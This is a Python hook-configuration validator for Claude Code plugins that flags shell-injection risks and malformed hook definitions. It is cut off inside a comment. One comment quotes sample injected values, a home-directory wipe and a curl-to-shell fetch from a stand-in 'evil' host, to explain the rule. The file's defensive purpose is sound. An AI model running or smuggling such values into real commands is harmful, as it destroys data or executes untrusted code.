#!/usr/bin/env python3
"""
Claude Plugins Validation - Hook Validator

Validates hook configuration files according to Claude Code hook spec.
Based on:
  - https://code.claude.com/docs/en/hooks.md
  - https://code.claude.com/docs/en/hooks-guide.md

Usage:
    uv run python scripts/validate_hook.py path/to/hooks.json
    uv run python scripts/validate_hook.py path/to/hooks.json --verbose
    uv run python scripts/validate_hook.py path/to/hooks.json --json

Exit codes:
    0 - All checks passed
    1 - CRITICAL issues found (hooks will not work)
    2 - MAJOR issues found (significant problems)
    3 - MINOR issues found (may affect behavior)
"""

from __future__ import annotations

import argparse
import ast
import difflib
import json
import os
import re
import shlex
import subprocess
import sys
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, cast

import cpv_lint_sandbox as lint_sandbox
from cpv_mod_capabilities import scan_mod_capabilities
from cpv_mod_register_scan import (
    BodyFinding,
    RegisterVerdict,
    scan_module_body,
    scan_register_export,
    undeclared_state_refs,
)
from cpv_parallel_runner import parallel_scan
from cpv_validation_common import (
    COLORS,
    HOOK_EVENTS_NO_AGENT,
    PLUGIN_ROOT_OPERATOR_FORM,
    VALID_HOOK_EVENTS,
    ValidationReport,
    ValidationResult,
    resolve_tool_command,
    save_report_and_print_summary,
)
from cpv_validation_common import (
    HOOK_EVENTS_COMMAND_ONLY as COMMAND_STRICT_EVENTS,
)
from cpv_validation_common import (
    HOOK_EVENTS_NO_PROMPT_OR_AGENT as COMMAND_ONLY_EVENTS,
)

# COMMAND_STRICT_EVENTS / COMMAND_ONLY_EVENTS are imported (aliased) from
# cpv_validation_common, which is the single source of truth for the per-event
# hook-type matrix. They used to be defined locally here, but that copy drifted
# from the shared one (it disagreed on whether PermissionDenied / TeammateIdle
# accept prompt/agent). Importing the shared sets makes drift impossible.
#   COMMAND_STRICT_EVENTS  (= HOOK_EVENTS_COMMAND_ONLY): tier 3 — SessionStart /
#       Setup fire before MCP servers connect → only `command` + `mcp_tool`.
#   COMMAND_ONLY_EVENTS    (= HOOK_EVENTS_NO_PROMPT_OR_AGENT): tier 2 — support
#       command/http/mcp_tool but NOT prompt/agent (Claude Code rejects those
#       at load time per the v2.1.142 changelog). Stop/SubagentStop/
#       PermissionDenied/TeammateIdle/TaskCreated are tier 1 (all five types)
#       and are intentionally absent from both sets.

# Events that support matchers
EVENTS_WITH_MATCHERS = {
    "PreToolUse",  # matcher: tool_name
    "PostToolUse",  # matcher: tool_name
    "PostToolUseFailure",  # matcher: tool_name
    "PermissionRequest",  # matcher: tool_name
    "Notification",  # matcher: notification_type (permission_prompt, idle_prompt, auth_success, elicitation_dialog)
    "PreCompact",  # matcher: manual, auto
    "PostCompact",  # matcher: manual, auto (v2.1.76)
    "Setup",  # matcher: init, maintenance — current event (hooks.md ### Setup)
    "SessionStart",  # matcher: startup, resume, clear, compact
    "SessionEnd",  # matcher: clear, resume, logout, prompt_input_exit, bypass_permissions_disabled, other (hooks.md L192)
    "SubagentStart",  # matcher: agent name (Bash, Explore, Plan, custom)
    "SubagentStop",  # matcher: agent name
    "ConfigChange",  # matcher: user_settings, project_settings, local_settings, policy_settings, skills
    "StopFailure",  # matcher: rate_limit, authentication_failed, billing_error, invalid_request, server_error, max_output_tokens, unknown (v2.1.78)
    "InstructionsLoaded",  # matcher: session_start, nested_traversal, path_glob_match, include, compact (v2.1.69)
    "Elicitation",  # matcher: MCP server name (v2.1.76)
    "ElicitationResult",  # matcher: MCP server name (v2.1.76)
    "FileChanged",  # matcher: filename/basename pattern (v2.1.83)
    "PermissionDenied",  # matcher: tool_name (v2.1.89) — fires when auto mode classifier denies
    "UserPromptExpansion",  # matcher: command_name (skill/command name) — fires when a prompt-type slash command expands
}

# Events that do NOT support matchers (matcher field is ignored). Per the hooks
# spec: these "don't support matchers and always fire on every occurrence. If
# you add a matcher field to these events, it is silently ignored."
EVENTS_WITHOUT_MATCHERS = {
    "UserPromptSubmit",
    "Stop",
    "TeammateIdle",
    "TaskCompleted",
    "TaskCreated",  # v2.1.84
    "WorktreeCreate",
    "WorktreeRemove",
    "CwdChanged",  # v2.1.83
    "PostToolBatch",  # v2.1.121 era — fires after a parallel tool batch resolves; matcher ignored
    "MessageDisplay",  # v2.1.152 — listed among the no-matcher-support events (hooks.md matcher table)
}

# Valid hook types (5 as of v2.1.118: command, http, mcp_tool, prompt, agent).
VALID_HOOK_TYPES = {"command", "http", "mcp_tool", "prompt", "agent"}

# ---------------------------------------------------------------------------
# CC v2.1.207 — ${user_config.*} in a SHELL-FORM command is REJECTED
# ---------------------------------------------------------------------------
# WHY (do not "simplify" this away): Claude Code v2.1.207 shipped a
# SHELL-INJECTION fix. Verbatim from the changelog:
#
#   "Plugin hooks/monitors/MCP headersHelper: ${user_config.*} in shell-form
#    commands is now rejected (shell-injection fix). Hooks: use exec form
#    (`args` array) or $CLAUDE_PLUGIN_OPTION_<KEY>; monitors and
#    headersHelper: read the value inside the script (config file or the
#    server's `env` block)."
#
# A shell-form command is a single string handed to a shell. Interpolating a
# user-supplied config value into it lets the VALUE carry shell metacharacters
# (`; rm -rf ~`, `$(curl evil|sh)`, backticks) that the shell then EXECUTES —
# the value escapes its argument slot and becomes code. Claude Code now refuses
# to run such a command, so a plugin shipping one is BROKEN at runtime as well
# as unsafe; hence CRITICAL, not a warning.
#
# THE WHOLE DISCRIMINATOR IS SHELL-FORM vs EXEC-FORM. Exec form
# (`{"command": "node", "args": ["...", "${user_config.x}"]}`) spawns the
# program directly with an argv vector — NO shell parses the value, so the
# value can never become code. Exec form therefore stays LEGAL and must NEVER
# be flagged. Flagging it would be a false positive on the very construct the
# spec prescribes as the fix.
#
# The token grammar is deliberately permissive (`[^{}]+` after the dot): any
# `${user_config.<anything>}` interpolation is the rejected shape, so an
# unusual/dotted key cannot slip through as a false negative.
USER_CONFIG_INTERP_RE = re.compile(r"\$\{user_config\.[^{}]+\}")

# Per-surface remediation, straight from the changelog. Each surface has a
# DIFFERENT legal alternative, so a single generic message would misdirect.
USER_CONFIG_REMEDIATION = {
    "hook": (
        "use exec form (move the value into the 'args' array, which is spawned "
        "directly with no shell) or read it from the $CLAUDE_PLUGIN_OPTION_<KEY> "
        "environment variable inside the script"
    ),
    "monitor": (
        "read the value inside the script itself (from a config file, or from the "
        "$CLAUDE_PLUGIN_OPTION_<KEY> environment variable) instead of interpolating "
        "it into the monitor's shell command"
    ),
    "headersHelper": (
        "read the value inside the helper script itself (from a config file, or from "
        "the MCP server's `env` block) instead of interpolating it into the "
        "headersHelper command"
    ),
}


def find_user_config_interpolations(text: object) -> list[str]:
    """Return every ``${user_config.<key>}`` token in ``text`` (CC v2.1.207).

    The single source of truth for the shell-injection rule. ``validate_mcp``
    (headersHelper) and ``validate_plugin`` (monitors + inline plugin.json
    hooks) import this rather than re-deriving the pattern — a second copy of
    the grammar would drift, and a drifted copy of a SECURITY rule is a false
    negative.

    ``text`` is typed ``object``, not ``str``, ON PURPOSE: every caller feeds it
    a value parsed from an untrusted plugin's JSON, where ``command`` may be a
    number, a list, or null in a malformed manifest. A validator must survive
    that input, so the isinstance guard is load-bearing — annotate it ``str``
    and the type checker (rightly) calls the guard unreachable, inviting someone
    to delete it and crash the scan on the first malformed plugin.

    Callers are responsible for the shell-form-vs-exec-form decision: this
    helper only finds the tokens, it does not judge the surface.
    """
    if not isinstance(text, str):
        return []
    return USER_CONFIG_INTERP_RE.findall(text)


def user_config_shell_finding(surface: str, tokens: list[str], where: str) -> str:
    """Build the CRITICAL message for a rejected shell-form interpolation.

    ``surface`` is one of ``USER_CONFIG_REMEDIATION``'s keys; ``where`` is a
    human-readable location (e.g. ``"hooks.json PreToolUse hook"``).
    """
    listed = ", ".join(sorted(set(tokens)))
    return (
        f"[RC-USERCFG-SHELL-INJECT] {where} interpolates {listed} into a SHELL-FORM "
        "command. Claude Code v2.1.207 REJECTS this (shell-injection fix) — the hook/"
        "monitor/helper will not run, and a config value carrying shell metacharacters "
        f"would otherwise execute as code. Fix: {USER_CONFIG_REMEDIATION[surface]}."
    )


def hook_is_exec_form(hook: object) -> bool:
    """True iff ``hook`` is an EXEC-FORM command hook (the v2.1.139 ``args`` argv).

    THIS PREDICATE IS THE WHOLE CC-v2.1.207 RULE. Exec form spawns ``command``
    directly with ``args`` as the argv vector — no shell ever parses the tokens,
    so a ``${user_config.*}`` value cannot escape its argument slot and become
    code. Shell form hands ONE string to a shell, where it can. Hence: flag the
    token in shell form, NEVER in exec form (exec form is the fix the changelog
    prescribes — flagging it would flag the remedy).

    FAIL-SAFE by construction: only a well-formed, NON-EMPTY list of ``args``
    counts as exec form. A missing / non-list / empty ``args`` is NOT exec form,
    so the shell-injection rule still applies to it. That is the conservative
    direction for a security rule — a malformed ``args`` is separately reported
    as a shape error, and we must never let a malformed one buy an exemption.

    ``hook`` is typed ``object`` for the same reason as
    ``find_user_config_interpolations``: callers feed it values parsed from an
    untrusted plugin's JSON, which may be any type at all.
    """
    if not isinstance(hook, dict):
        return False
    args = hook.get("args")
    return isinstance(args, list) and bool(args)


_PLUGIN_ROOT_TOKEN = "${CLAUDE_PLUGIN_ROOT}"  # ubs:ignore[py.security.hardcoded-secrets] -- FP: literal is the CLAUDE_PLUGIN_ROOT placeholder text, not a credential


def unquoted_plugin_root_in_shell(command: object) -> bool:
    """True iff a SHELL-FORM ``command`` has ``${CLAUDE_PLUGIN_ROOT}`` outside quotes.

    CC v2.1.281's `claude plugin validate` warns on this: the substituted plugin
    path is word-split by the shell, so the command breaks on a path with a space.
    Double AND single quotes both protect it — CC substitutes the text before the
    shell runs, so `'${CLAUDE_PLUGIN_ROOT}/x'` is a quoted literal path.

    Same quote semantics as ``_split_compound_command`` (single quotes are
    literal to the closing quote; a backslash inside double quotes or outside
    quotes escapes the next char). Scope is the BRACED form only — CC's check
    names ``${CLAUDE_PLUGIN_ROOT}``; bare ``$CLAUDE_PLUGIN_ROOT`` is deliberately
    out of scope. Public so monitor validation in validate_plugin.py can reuse it.
    """
    if not isinstance(command, str) or _PLUGIN_ROOT_TOKEN not in command:
        return False
    in_single = in_double = False
    i, n = 0, len(command)
    while i < n:
        c = command[i]
        if in_single:
            in_single = c != "'"
        elif c == "\\" and i + 1 < n:
            i += 2
            continue
        elif c == '"':
            in_double = not in_double
        elif c == "'" and not in_double:
            in_single = True
        elif not in_double and command.startswith(_PLUGIN_ROOT_TOKEN, i):
            return True
        i += 1
    return False

# NOTE: COMMAND_ONLY_EVENTS (tier 2 — no prompt/agent) and COMMAND_STRICT_EVENTS
# (tier 3 — command/mcp_tool only) are imported at the top of this module from
# cpv_validation_common, the single source of truth for the per-event hook-type
# matrix. SessionStart lives ONLY in COMMAND_STRICT_EVENTS (the leading `if` in
# validate_single_hook always wins over the COMMAND_ONLY `elif`), and
# Stop/SubagentStop/PermissionDenied/TeammateIdle/TaskCreated are tier 1 (all
# five types) so they are absent from both sets.

# Common tool names for matcher validation hints
COMMON_TOOL_NAMES = {
    "Bash",
    "Read",
    "Write",
    "Edit",
    "Glob",
    "Grep",
    "Task",
    "Agent",
    "WebFetch",
    "WebSearch",
    "NotebookEdit",
    "EnterWorktree",
    "ExitWorktree",
    "ToolSearch",
    "TaskCreate",
    "CronCreate",
    "CronDelete",
    "CronList",
    "LSP",
    "Skill",
    "AskUserQuestion",
    "PowerShell",  # v2.1.84 — Windows opt-in preview
    "SendMessage",  # Agent teams — message teammates or resume subagents
    # TeamCreate/TeamDelete were removed in v2.1.178 (no longer in tools-reference);
    # SendMessage is the only surviving agent-team tool.
    "ListMcpResourcesTool",
    "ReadMcpResourceTool",
}

# Common notification types (hooks.md Notification matcher table = 12 values).
# ``agent_needs_input`` / ``agent_completed`` are the agent-lifecycle triggers
# added in Claude Code v2.1.198. ``elicitation_complete`` / ``elicitation_response``
# are documented Notification matcher values (hooks.md); without them a legit
# value drew a spurious INFO "unknown type".
# ``elicitation_url_dialog`` and the three ``quota_auto_resume_*`` values
# (v2.1.234+) are documented matcher values (hooks.md Notification table,
# ~L2255-2270) added by the 2026-09-28 docs-drift sync — same FP class: a
# legit matcher drew a spurious "unknown type" INFO.
COMMON_NOTIFICATION_TYPES = {
    "permission_prompt",
    "idle_prompt",
    "auth_success",
    "elicitation_dialog",
    "elicitation_url_dialog",
    "elicitation_complete",
    "elicitation_response",
    "agent_needs_input",
    "agent_completed",
    "quota_auto_resume_fired",
    "quota_auto_resume_stale",
    "quota_auto_resume_disabled",
}

# Compact trigger types
COMPACT_TRIGGERS = {"manual", "auto"}

# Setup trigger types
SETUP_TRIGGERS = {"init", "maintenance"}

# SessionStart source types
SESSION_START_SOURCES = {"startup", "resume", "clear", "compact", "fork"}  # v2.1.212/.214 — a session begun via /fork reports source "fork"

# SessionEnd reason values (hooks.md L192).
# `bypass_permissions_disabled` was added in a later v2.1.x point release alongside
# `prompt_input_exit`; CPV accepts it as of v2.22.0 (spec-audit-3 §1.5).
SESSION_END_REASONS = {
    "clear",
    "resume",
    "logout",
    "prompt_input_exit",
    "bypass_permissions_disabled",
    "other",
}

# StopFailure error values (hooks.md StopFailure matcher table = 10 values).
# `overloaded`, `oauth_org_not_allowed`, `model_not_found` are documented
# StopFailure error values; without them a legit value drew a spurious INFO
# "unknown error".
STOPFAILURE_ERRORS = {
    "rate_limit",
    "overloaded",
    "authentication_failed",
    "oauth_org_not_allowed",
    "billing_error",
    "invalid_request",
    "model_not_found",
    "server_error",
    "max_output_tokens",
    # account_on_hold + cloud_credential_error: listed in hooks.md's StopFailure
    # matcher table (CC ≤v2.1.281); absent here they drew a spurious "unknown
    # matcher value" INFO on a correct hook.
    "account_on_hold",
    "cloud_credential_error",
    "unknown",
}

# InstructionsLoaded load_reason values (hooks.md L201 + L787).
# `compact` fires when instruction files are re-loaded after a compaction event.
INSTRUCTIONS_LOADED_REASONS = {
    "session_start",
    "nested_traversal",
    "path_glob_match",
    "include",
    "compact",
}

# ConfigChange source values (hooks.md L197).
CONFIG_CHANGE_SOURCES = {
    "user_settings",
    "project_settings",
    "local_settings",
    "policy_settings",
    "skills",
}

# PreToolUse `permissionDecision` output values (hooks.md L984, L1013-1053).
# `"defer"` was added in Claude Code v2.1.89+ and only applies in non-interactive
# `-p` mode. Precedence: deny > defer > ask > allow.
#
# CPV does not currently validate the output JSON schema of hook responses, but
# this constant is exported so downstream validators and tests can reference the
# authoritative allowed-values set.
PRETOOLUSE_PERMISSION_DECISIONS = {"allow", "deny", "ask", "defer"}

# PreToolUse `hookSpecificOutput` known fields (hooks.md L1013-1053 and
# v2.1.110 `additionalContext` retention on tool failure — GAP-19).
# `additionalContext` was added as a retention field for context that should
# survive tool failure. CPV does not currently validate hook *output* shape,
# but exposing this constant prevents downstream validators from flagging
# `additionalContext` as unknown should output validation ever land.
PRETOOLUSE_HOOK_SPECIFIC_OUTPUT_FIELDS = {
    "hookEventName",  # hooks.md L1015 — required, == "PreToolUse"
    "permissionDecision",  # see PRETOOLUSE_PERMISSION_DECISIONS
    "permissionDecisionReason",  # free-form explanation
    "additionalContext",  # v2.1.110 — retained on tool failure (GAP-19)
}

# PostToolUse / PostToolUseFailure `hookSpecificOutput` known fields.
# v2.1.121 — PostToolUse hooks can replace tool output via
# `hookSpecificOutput.updatedToolOutput` for ALL tools (previously MCP-only).
# v2.1.119 — PostToolUse and PostToolUseFailure hook *inputs* now carry
# `duration_ms` (tool execution time, excluding permission prompts and
# PreToolUse hooks). CPV does not validate runtime hook stdin shape, so the
# constant lives in POSTTOOLUSE_HOOK_INPUT_FIELDS for future use.
POSTTOOLUSE_HOOK_SPECIFIC_OUTPUT_FIELDS = {
    "hookEventName",  # == "PostToolUse" or "PostToolUseFailure"
    "updatedToolOutput",  # v2.1.121 — replaces tool output (string OR object)
    "additionalContext",  # echoed from PreToolUse retention pattern
}

# Hook *input* fields delivered to EVERY hook's stdin, regardless of event.
# Authoritative for hook scripts that parse `JSON.parse(stdin)`.
# Per hooks-reference.md every hook receives at least these five fields.
# v2.1.133 added the nested `effort` object (with `level` sub-key) so the
# hook can read `effort.level` to know the active reasoning tier.
GENERIC_HOOK_INPUT_FIELDS = {
    "hook_event_name",  # canonical event-name field (lowercase per stdin spec)
    "session_id",
    "transcript_path",
    "cwd",
    "effort",  # v2.1.133 — nested object with `level` sub-key (low/medium/high/xhigh/max)
}

# PostToolUse / PostToolUseFailure hook *input* fields (stdin-side).
# Authoritative for hook scripts that parse `JSON.parse(stdin)`.
# Composes the generic baseline with PostToolUse-specific tool-level keys.
POSTTOOLUSE_HOOK_INPUT_FIELDS = GENERIC_HOOK_INPUT_FIELDS | {
    "tool_name",
    "tool_input",
    "tool_response",  # PostToolUse only
    "tool_error",  # PostToolUseFailure only
    "duration_ms",  # v2.1.119 — tool execution time
}

# Stop / SubagentStop hook *input* fields (stdin-side). CC v2.1.145 extended
# the Stop hook payload with ``background_tasks`` and ``session_crons`` so a
# Stop hook can know whether the session has pending background work or
# scheduled crons before deciding whether to block stop. ``stop_hook_active``
# is the historical boolean that tells the hook itself it's being invoked.
# Authoritative for hook scripts that parse ``JSON.parse(stdin)`` on
# Stop / SubagentStop events.
STOP_HOOK_INPUT_FIELDS = GENERIC_HOOK_INPUT_FIELDS | {
    "stop_hook_active",  # historical — boolean, true while this Stop hook runs
    "background_tasks",  # v2.1.145 — list of pending background-task descriptors
    "session_crons",  # v2.1.145 — list of scheduled session-cron entries
}

# Permission-update-entry type enum (hooks.md L1115-1141, PermissionRequest
# output schema). 6 types total. Exposed for downstream validators.
# CPV-P2-m2 requested these constants exist even if unused by today's
# validators so that future output validation doesn't have to rediscover them.
PERMISSION_UPDATE_TYPES = {
    "addRules",
    "replaceRules",
    "removeRules",
    "setMode",
    "addDirectories",
    "removeDirectories",
}

# Permission-update `behavior` enum (hooks.md L1121).
PERMISSION_BEHAVIORS = {"allow", "deny", "ask"}

# Permission-update `destination` enum (hooks.md L1134-1139).
PERMISSION_DESTINATIONS = {
    "session",
    "localSettings",
    "projectSettings",
    "userSettings",
}

# PermissionDenied `hookSpecificOutput` fields (plugins-reference.md L117:
# "Return `{retry: true}` to tell the model it may retry the denied tool call.")
# GAP-17: recognizing this output shape. When the output dict is parsed (not
# currently wired into the validator pipeline), `retry` must be a boolean.
PERMISSION_DENIED_HOOK_SPECIFIC_OUTPUT_FIELDS = {
    "hookEventName",  # == "PermissionDenied"
    "retry",  # boolean — tell the model to retry the denied call
}


def validate_permission_denied_output(output: Any) -> list[str]:
    """Validate a PermissionDenied hook's JSON output shape.

    GAP-17: plugins-reference.md L117 states PermissionDenied hooks return
    ``{retry: true}`` to tell the model it may retry the denied tool call.
    This helper is not wired into the main validator pipeline (CPV does not
    currently execute hooks to capture their output), but is exposed so that
    future output validation, integration tests, and hooks authored alongside
    CPV can confirm the shape.

    Returns a list of human-readable issue strings; an empty list means OK.
    Each issue is MINOR-class (the hook still runs, the model just can't
    retry in the expected way).
    """
    issues: list[str] = []
    if not isinstance(output, dict):
        return [f"PermissionDenied hook output must be a JSON object, got {type(output).__name__}"]
    # Accept hookSpecificOutput wrapper or flat shape — both are observed in
    # the spec examples. If wrapped, unwrap to look at the inner shape.
    payload = output.get("hookSpecificOutput", output)
    if not isinstance(payload, dict):
        return ["PermissionDenied hookSpecificOutput must be a JSON object"]
    if "retry" in payload and not isinstance(payload["retry"], bool):
        issues.append(
            f"PermissionDenied 'retry' must be a boolean (plugins-reference.md L117), "
            f"got {type(payload['retry']).__name__}"
        )
    return issues


# Environment variables available in hooks are sourced from
# cpv_validation_common.VALID_PLUGIN_ENV_VARS + is_valid_plugin_env_var
# (which also accepts the dynamic CLAUDE_PLUGIN_OPTION_<KEY> pattern).
# Do NOT maintain a local copy here — it will diverge.

# Script extensions that should be linted
LINTABLE_EXTENSIONS = {
    ".sh": "bash",
    ".bash": "bash",
    ".py": "python",
    ".js": "javascript",
    ".ts": "typescript",
}

# Shell builtins / side-effect-only simple commands — when a compound hook
# command begins with one of these, it has no script payload and we move on
# to the NEXT simple command to find the actual invocation.
#   e.g. `unset VIRTUAL_ENV; python3 foo.py`  → skip "unset VIRTUAL_ENV", scan "python3 foo.py"
#   e.g. `cd /tmp && python3 foo.py`          → skip "cd /tmp", scan "python3 foo.py"
SHELL_NOOPS = {
    "unset",
    "export",
    "cd",
    "source",
    ".",
    "set",
    "shift",
    "alias",
    "umask",
    "ulimit",
    "pushd",
    "popd",
}

# Matches a bash-style environment-variable assignment prefix like `FOO=bar`
# which, per POSIX shell semantics, exports FOO=bar for the NEXT command:
#   e.g. `NODE_ENV=production node foo.js`
#   e.g. `PYTHONPATH=./lib python3 foo.py`
# These tokens must be SKIPPED when hunting for the interpreter — they are
# not the command itself. The variable name must start with a letter/_.
_ENV_ASSIGNMENT_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")

# TRDD-K7UDCVTD: the operator spellings of the plugin root (`${CLAUDE_PLUGIN_ROOT:-.}`)
# and the unbraced name. The trailing boundary keeps `$CLAUDE_PLUGIN_ROOTX` and
# `$CLAUDE_PLUGIN_ROOT_EXTRA`, which are other variables, from being resolved.
_PLUGIN_ROOT_OPERATOR_RE = re.compile(PLUGIN_ROOT_OPERATOR_FORM)
_PLUGIN_ROOT_UNBRACED_RE = re.compile(r"\$CLAUDE_PLUGIN_ROOT(?![A-Za-z0-9_])")

# Python stdlib module names — everything NOT in this set (and not a local
# sibling module inside the plugin's scripts/ dir) is treated as third-party.
# Python 3.10+: sys.stdlib_module_names is the authoritative source.
# For older Pythons we supply a conservative fallback. CPV itself requires
# Python 3.11+ (see pyproject.toml) so this fallback is a safety net only.
_STDLIB_FALLBACK = frozenset(
    {
        "abc",
        "argparse",
        "ast",
        "asyncio",
        "base64",
        "binascii",
        "bisect",
        "builtins",
        "bz2",
        "calendar",
        "cgi",
        "cmath",
        "cmd",
        "codecs",
        "collections",
        "colorsys",
        "compileall",
        "concurrent",
        "configparser",
        "contextlib",
        "contextvars",
        "copy",
        "csv",
        "ctypes",
        "curses",
        "dataclasses",
        "datetime",
        "dbm",
        "decimal",
        "difflib",
        "dis",
        "doctest",
        "email",
        "encodings",
        "enum",
        "errno",
        "fcntl",
        "filecmp",
        "fileinput",
        "fnmatch",
        "fractions",
        "ftplib",
        "functools",
        "gc",
        "getopt",
        "getpass",
        "gettext",
        "glob",
        "graphlib",
        "grp",
        "gzip",
        "hashlib",
        "heapq",
        "hmac",
        "html",
        "http",
        "imaplib",
        "imp",
        "importlib",
        "inspect",
        "io",
        "ipaddress",
        "itertools",
        "json",
        "keyword",
        "lib2to3",
        "linecache",
        "locale",
        "logging",
        "lzma",
        "mailbox",
        "mailcap",
        "marshal",
        "math",
        "mimetypes",
        "mmap",
        "modulefinder",
        "multiprocessing",
        "netrc",
        "numbers",
        "operator",
        "optparse",
        "os",
        "pathlib",
        "pdb",
        "pickle",
        "pickletools",
        "pkgutil",
        "platform",
        "plistlib",
        "poplib",
        "posix",
        "posixpath",
        "pprint",
        "profile",
        "pstats",
        "pty",
        "pwd",
        "py_compile",
        "pyclbr",
        "pydoc",
        "queue",
        "quopri",
        "random",
        "re",
        "readline",
        "reprlib",
        "resource",
        "rlcompleter",
        "runpy",
        "sched",
        "secrets",
        "select",
        "selectors",
        "shelve",
        "shlex",
        "shutil",
        "signal",
        "site",
        "smtplib",
        "sndhdr",
        "socket",
        "socketserver",
        "spwd",
        "sqlite3",
        "ssl",
        "stat",
        "statistics",
        "string",
        "stringprep",
        "struct",
        "subprocess",
        "sys",
        "sysconfig",
        "syslog",
        "tabnanny",
        "tarfile",
        "telnetlib",
        "tempfile",
        "termios",
        "textwrap",
        "threading",
        "time",
        "timeit",
        "tkinter",
        "token",
        "tokenize",
        "tomllib",
        "trace",
        "traceback",
        "tracemalloc",
        "tty",
        "turtle",
        "types",
        "typing",
        "unicodedata",
        "unittest",
        "urllib",
        "uu",
        "uuid",
        "venv",
        "warnings",
        "wave",
        "weakref",
        "webbrowser",
        "winreg",
        "winsound",
        "wsgiref",
        "xdrlib",
        "xml",
        "xmlrpc",
        "zipapp",
        "zipfile",
        "zipimport",
        "zlib",
        "zoneinfo",
    }
)
PYTHON_STDLIB_MODULES: frozenset[str] = (
    frozenset(sys.stdlib_module_names) if hasattr(sys, "stdlib_module_names") else _STDLIB_FALLBACK
)


@dataclass(frozen=True)
class ScriptRef:
    """A reference to a script invoked by a hook command.

    invocation_mode captures HOW the script is being launched, which determines
    whether third-party imports will resolve at runtime:
      - "direct"              → `./foo.py` or `/abs/foo.sh` (first token IS the script)
      - "interpreter-python"  → `python3 foo.py` — runs under the hook's ambient
                                python3; third-party imports fail unless globally
                                installed or PEP 723 metadata + uv.
      - "uv-run-script"       → `uv run --script foo.py` — uv resolves deps from
                                the script's PEP 723 inline metadata block.
      - "uv-run-with"         → `uv run --with pkg[,pkg] foo.py` — deps supplied
                                explicitly on the command line.
      - "venv-python"         → `${CLAUDE_PLUGIN_DATA}/.venv/bin/python foo.py` —
                                runs inside a plugin-scoped venv (which must be
                                set up by a SessionStart install hook).
      - "node" / "bash" / "ruby" / "perl" / "php" → language-specific; no Python
                                runtime-dep reconciliation applies.
    """

    path: Path
    invocation_mode: str
    simple_command: tuple[str, ...] = field(default_factory=tuple)
    # For uv-run-with: the packages passed via --with flags.
    explicit_deps: tuple[str, ...] = field(default_factory=tuple)


@dataclass
class HookValidationReport(ValidationReport):
    """Hook validation report with hook-specific metadata."""

    hook_path: str = ""


def validate_json_structure(hook_path: Path, report: ValidationReport) -> dict[str, Any] | None:
    """Validate hooks.json exists and is valid JSON."""
    if not hook_path.exists():
        report.critical(f"Hook file not found: {hook_path}")
        return None

    try:
        content = hook_path.read_text(encoding="utf-8")
        data = json.loads(content)
        report.passed("Valid JSON syntax")
        return cast(dict[str, Any], data)
    except json.JSONDecodeError as e:
        report.critical(f"Invalid JSON: {e.msg} at line {e.lineno}")
        return None


def validate_top_level_structure(data: Any, report: ValidationReport) -> bool:
    """Validate top-level structure of hooks.json."""
    if not isinstance(data, dict):
        report.critical("Root must be a JSON object")
        return False

    # Optional description field
    if "description" in data:
        desc = data["description"]
        if not isinstance(desc, str):
            report.major(f"'description' must be a string, got {type(desc).__name__}")
        else:
            report.passed(f"Description: {desc[:50]}...")

    # Check for 'disableAllHooks' field (valid top-level boolean)
    if "disableAllHooks" in data:
        if not isinstance(data["disableAllHooks"], bool):
            report.major(f"'disableAllHooks' must be a boolean, got {type(data['disableAllHooks']).__name__}")
        else:
            report.passed(f"disableAllHooks: {data['disableAllHooks']}")

    # Check for unknown top-level fields. `$schema` is a standard JSON Schema
    # declaration recognized by editors and linters and should not be flagged.
    # `modules` is the v2.1.287 Claude Mods surface: a bare mods hooks.json is
    # valid with ONLY `modules` and no `hooks` (mods-create.md:136-141), so the
    # required check below is hooks-OR-modules.
    known_top_level = {"hooks", "description", "disableAllHooks", "$schema", "modules"}
    for key in data:
        if key not in known_top_level:
            report.warning(f"Unknown top-level field '{key}' in hooks config")

    # Check for 'hooks' key — OR 'modules' (v2.1.287 mods). A hooks.json with
    # NEITHER stays CRITICAL. One relax here covers both ingestion surfaces
    # (standalone + inline/path-form via validate_hooks_data SSOT).
    if "hooks" not in data and "modules" not in data:
        report.critical("Missing required 'hooks' object (or 'modules' for a mod)")
        return False

    # modules-without-hooks: a bare mod file — no event map to walk.
    if "hooks" not in data:
        report.passed("Valid top-level structure (mod: modules, no hooks map)")
        return True

    hooks = data["hooks"]
    if not isinstance(hooks, dict):
        report.critical(f"'hooks' must be an object, got {type(hooks).__name__}")
        return False

    report.passed("Valid top-level structure")
    return True


# v2.1.287 Claude Mods (mods-reference.md "## Files"): the hooks module may be
# named only with these extensions. A WRONG EXTENSION is MAJOR (oracle-probed
# 2026-10-05, TRDD-TLCJ9LPE item 8: CC errors on a non-listed extension).
# Missing/outside-root paths are MAJOR too (companion-file shape, same as the
# manifest path checks).
MOD_MODULE_EXTENSIONS = {".js", ".mjs", ".cjs", ".jsx", ".ts", ".mts", ".cts", ".tsx"}

# TRDD-775XK7HE: the `register` export scan reads the whole module into memory
# and lexes it in pure Python; a hooks module above 2 MiB is not a hand-written
# entry point, so it is reported as undecided (INFO) instead of being scanned.
_MOD_REGISTER_MAX_BYTES = 2 * 1024 * 1024
# Severity per rejection code. Every R-code is an error exit (exit 1) of
# `claude plugin validate` 2.1.332 on the 95 rejection fixtures, so MAJOR
# (publish-blocking, the convention for oracle-probed CC errors); not CRITICAL
# because the runtime effect is untested (TRDD-775XK7HE D1). Held-out gate B.7
# (2026-11-27, mod-finder catalogue, native verdicts from claude 2.1.331): 0
# R-codes on 9265 of the 9279 natively accepted modules not used for tuning
# (14 not fetched), and R1 on both records where native printed "no export
# named register" (2 catalogue fixtures; a lower bound, since native may stop
# at an earlier error). R2-R7 never fired on real code, so their positive
# evidence is the synthetic fixtures only. A false MAJOR on an accepted mod is a
# release blocker: re-run the sweep before widening a rule.
_MOD_REGISTER_SEVERITY: dict[str, str] = {code: "MAJOR" for code in ("R1", "R2", "R3", "R4", "R5", "R6", "R7")}

# TRDD-29QP66H2 batch 1 (gap items C2, C3, C4, C9): module-body rules, each a
# native error of `claude plugin validate` 2.1.332 on the fixtures named at the
# message. Severity bar of TRDD-775XK7HE (R1-R7 comment above): MAJOR only when
# (1) the rule matches native on every fixture and probe, and (2) a held-out
# sweep of the natively-accepted catalogue (mod-finder snapshot d6ae7485, claude
# 2.1.331 verdicts, 9494 fetched modules; split fixed before the first run:
# dev = idx % 5 == 0, held-out = the rest; the dev slice found two rule
# defects, TS `import("x")` types and annotated consts, fixed before the
# held-out run, which then ran once with no rule change) finds nothing:
#   C2   0 findings on 7418 held-out accepted modules (8 with a telemetry hook); 2 true positives on failed records.
#   C3   0 findings on 7418 (1170 with turn.step/process.spawn); 3 INFO for imported hook names.
